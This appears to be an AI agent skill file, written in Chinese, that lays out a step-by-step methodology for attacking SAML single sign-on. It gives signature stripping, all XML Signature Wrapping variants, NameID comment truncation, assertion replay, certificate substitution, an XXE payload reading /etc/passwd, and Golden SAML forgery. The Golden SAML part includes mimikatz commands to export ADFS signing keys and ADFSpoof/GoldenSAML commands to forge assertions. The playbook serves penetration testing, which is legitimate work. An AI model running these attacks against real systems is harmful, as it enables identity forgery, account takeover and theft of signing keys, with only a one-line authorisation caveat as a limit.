---
disable-model-invocation: true
name: saml-sso-attack
description: "SAML 2.0 单点登录攻击方法论。当目标使用 SAML SSO（Okta/Azure AD/ADFS/Keycloak/OneLogin/金蝶/泛微等）、登录流程出现 SAMLResponse 或 RelayState 参数、存在 /saml/ /adfs/ls/ /sso/ 端点、POST 表单包含 base64 的 XML 时使用。覆盖 XML 签名包裹（XSW 全部变体）、签名剥离、断言伪造、Golden SAML、证书混淆、XXE、断言重放、NameID 注释截断、SubjectConfirmation 缺失"
metadata:
  tags: "saml,sso,idp,sp,assertion,xsw,xml-signature-wrapping,golden-saml,adfs,okta,azure-ad,keycloak,relaystate,single-signout,签名绕过,断言,身份认证,免密登录"
  category: "exploit"
---

# SAML 2.0 单点登录攻击

SAML 的信任模型是「SP 无条件相信 IdP 签过的断言」。所有攻击归根到底只有两条路：
1. **让 SP 验签通过但读到另一份断言**（XSW / 签名剥离 / 证书混淆）
2. **拿到 IdP 签名能力**（Golden SAML / 私钥泄露）

## Phase 0 — 判定目标形态（先做，决定后面所有动作）

抓一次完整登录流量，确认：

| 判定项 | 怎么看 | 意义 |
|---|---|---|
| SP-initiated 还是 IdP-initiated | 访问业务系统后是否 302 到 IdP | IdP-initiated 直接接受未请求断言，更易打 |
| POST 还是 Redirect 绑定 | SAMLResponse 在 body（base64）还是 URL（deflate） | POST 绑定可改包，Redirect 需先 inflate |
| 是否强制签名 | 删掉 `<ds:Signature>` 后重放 | 不验签 = 直接结束战斗 |
| 签名算法 | `SignatureMethod Algorithm=` | RSA-SHA1 可试算法混淆 |
| 是否校验 Audience/Recipient/Destination | 改这三项后重放 | 不校验 = 可跨站重放 |
| 是否校验 InResponseTo | 去掉该属性后重放 | 不校验 = 可绕过 CSRF 防护，配合已登录用户打 |

快速解码：

```bash
# POST 绑定
echo "$SAMLResponse" | base64 -d > saml.xml
# Redirect 绑定（deflate + base64）
python3 -c "import sys,zlib,base64;d=sys.stdin.read().strip();print(zlib.decompress(base64.b64decode(d),-15).decode())" <<< "$SAMLResponse"
# 格式化查看
xmllint --format saml.xml
```

## Phase 1 — 低垂果实（按代价排序，逐个试）

### 1.1 签名剥离
删掉 `<ds:Signature>` 整段，只留 `<saml:Assertion>`，重放。判据：SP 登录成功。
变体：只删 Signature 保留 `<ds:SignedInfo>`、把 Signature 移到 Assertion 外部、把整个 Assertion 换成未签名副本（原签名挪进 `<Extensions>`）。

### 1.2 断言篡改（当签名不覆盖关键字段时）
签名默认只覆盖 `<ds:SignedInfo>` 中 `Reference URI="#断言ID"` 指向的**被引用元素**。若 SP 实现有缺陷，可只改这些字段：
- `<NameID>` 改成管理员账号
- `<Attribute Name="role">` / `groups` 改成 admin
- `<Conditions NotBefore/NotOnOrAfter>` 延长有效期
- `<SubjectConfirmationData Recipient/InResponseTo>` 置空

判据：改哪个字段后仍登录成功，就是该字段不在验签范围内——记下这个字段，它同时是后续 XSW 的落点。

### 1.3 XML 注释截断 NameID
`<NameID>admin@corp.com<!--x-->.evil.com</NameID>`
某些 SP 解析 XML 时按字符串截断（看到 `<!--` 就停），而 IdP 用标准 XML 解析器读完整值。**这是「认证混淆」而非验签绕过**：登录成 admin 但签名合法。判据：能登录 admin，且登录后显示的账号与断言原文不一致。

### 1.4 断言重放
同一份 SAMLResponse 隔 60 秒再发一次。很多 SP 只校验试时间窗，不记 OneTimeUse。
判据：第二次仍登录成功 → 可做重放型权限维持，也可用于「已拿到别人流量」时的被动接管。

## Phase 2 — XSW（XML Signature Wrapping）全部变体

原理：签名合法（引用 ID 匹配），但 SP 取断言时取到了**另一份**。攻击者把签名原样保留，把伪造断言塞进 SP 实际读取的位置。

SAML Raider（Burp 插件）内置 8 种变体，手工构造时按下面顺序试，**每试一种就重放看是否登录成功**：

| 变体 | 手法 |
|---|---|
| XSW-1 | 伪造断言放前面，签名断言的 ID 改成别的 |
| XSW-2 | 伪造断言作签名断言的兄弟节点，签名指向原 ID |
| XSW-3 | 伪造断言嵌进 `<Extensions>` |
| XSW-4 | 伪造断言放进 `<Subject>` |
| XSW-5 | 原断言包在 `<Object>` 里，伪造断言在外层 |
| XSW-6 | 复制原断言，签名副本放 `<Object>`，伪造断言用原 ID |
| XSW-7 | 利用 ID 重复：两个断言同 ID，一个签名一个伪造 |
| XSW-8 | 命名空间混淆，把伪造断言放不同 ns |

判据：SP 验签通过（无报错）但登录身份变成伪造断言里的账号。**报错信息本身有价值**——「Signature verification failed」= 验签覆盖了；「Assertion not found」= SP 按某种路径找断言，调整包裹位置继续。

## Phase 3 — 证书与算法层攻击

### 3.1 自签证书替换（SP 未固定证书时）
```bash
openssl req -x509 -newkey rsa:2048 -keyout key.pem -out cert.pem -days 365 -nodes -subj "/CN=idp"
```
把 SAML 里的 `<ds:X509Certificate>` 换成自签证书，用 key.pem 重新签名断言。判据：登录成功 = SP 只验签不校验证书来源，可无限伪造任意身份。

### 3.2 签名算法混淆
- `RSA-SHA1` → 试 `HMAC-SHA256`，密钥用公钥原文（部分库实现缺陷）
- 空白签名：`r=0,s=0` 的 ECDSA 空签名（CVE-2022-21449，Java 15-17.0.2 等受影响），签名直接置零
- 注释截断 SignatureMethod URI

### 3.3 XXE（SAML 解析点）
```xml
<!DOCTYPE saml [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
...<NameID>&xxe;</NameID>
```
盲 XXE 用参数实体外带。SAML 数字签名规范要求禁用 DTD，但实现常忽略。

## Phase 4 — Golden SAML（拿到 IdP 签名密钥后的核弹）

前置：拿到 ADFS/Okta 的 token signing 私钥。

ADFS 密钥位置：
```powershell
# ADFS 服务器上，管理员权限
# 方式1：导出 ADFS 配置中的加密证书
Get-AdfsCertificate -CertificateType Token-Signing
# 方式2：从 DPAPI 保护的证书存储导出
mimikatz # crypto::certificates /export /systemstore:LOCAL_MACHINE
# 方式3：直接读 ADFS 服务账号的 DPAPI blob
mimikatz # dpapi::capi /in:<blob>
```

伪造任意用户任意属性的断言（工具：`GoldenSAML`、`shimit`、`ADFSpoof`）：
```powershell
ADFSpoof.exe -l -d corp.local -s https://adfs.corp.local/adfs/services/trust/2005/usernamemixed
GoldenSAML -domain corp.local -idp ADFS -cert cert.pem -key key.pem -user administrator
```
判据：能生成任意目标的 SAMLResponse 并登录云平台（Azure/Office365/AWS SSO）。**这条链的价值在于跨出内网直取云。**

## Phase 5 — 其他落点

- **SAML 重定向劫持**：RelayState 未校验时，登录后跳转到外部域 → token 泄露
- **IdP-initiated 冒充**：直接 POST 到 SP 的 ACS URL（`/saml/consume`、`/adfs/ls/`），跳过 IdP 交互
- **ACS URL 校验缺失**：改 `Destination`/`Recipient` 到攻击者控制的 SP（若 SP 端也接受）
- **SLO（单点登出）注入**：`SAMLRequest` 的 LogoutRequest 无签名校验 → 强制登出他人（DoS）或注入

## 工具与请求模板

```bash
# 解码/编码
python3 -c "import base64;print(base64.b64decode('$SAML').decode())"

# 重放（POST 绑定）
curl -k -i -X POST "$ACS_URL" \
  -d "SAMLResponse=$(base64 -w0 payload.xml)" \
  -d "RelayState=$RELAY" -b "cookie.jar"

# 批量跑 XSW 变体
python3 samlraider.py --request req.txt --variants 1-8 --target https://sp/acs
```

## 判据汇总

| 现象 | 结论 |
|---|---|
| 删签名后登录成功 | 不验签，最高危，直接伪造任意身份 |
| 改 NameID 成功 | 签名未覆盖断言体，可横向伪造身份 |
| 自签证书通过 | 证书校验缺失，可完全离线伪造 |
| XSW 成功 | 签名校验与断言解析分离，可绕过 |
| 报错「Signature required」 | 强制验签，转 Phase 1.2/1.3 或 Phase 4 |
| 报错「Audience mismatch」 | Audience 校验存在，换 IdP-initiated 或伪造 Audience |

## 失败转向

- 全程强验签 + 证书固定 → 放弃断断层，转 **Phase 0 的 InResponseTo/Audience 缺失** 做 CSRF 型账号绑定，或找 IdP 自身的 CVE（Zabbix CVE-2022-23131、Keycloak、ADFS 已知漏洞查 kb 分类）
- 有内网立足点 → 查 ADFS 服务器（`adbssrv` 主机、`/adfs/ls/`），走 Golden SAML
- 云环境（Azure AD）→ 查是否有 ADFS 同步，有则 Golden SAML 是环回链

## 安全边界

全程在授权范围内操作。断言伪造/证书替换类动作会影响目标身份体系，执行前明确影响面；Golden SAML 属于最高敏感操作，仅在有明确授权时执行。
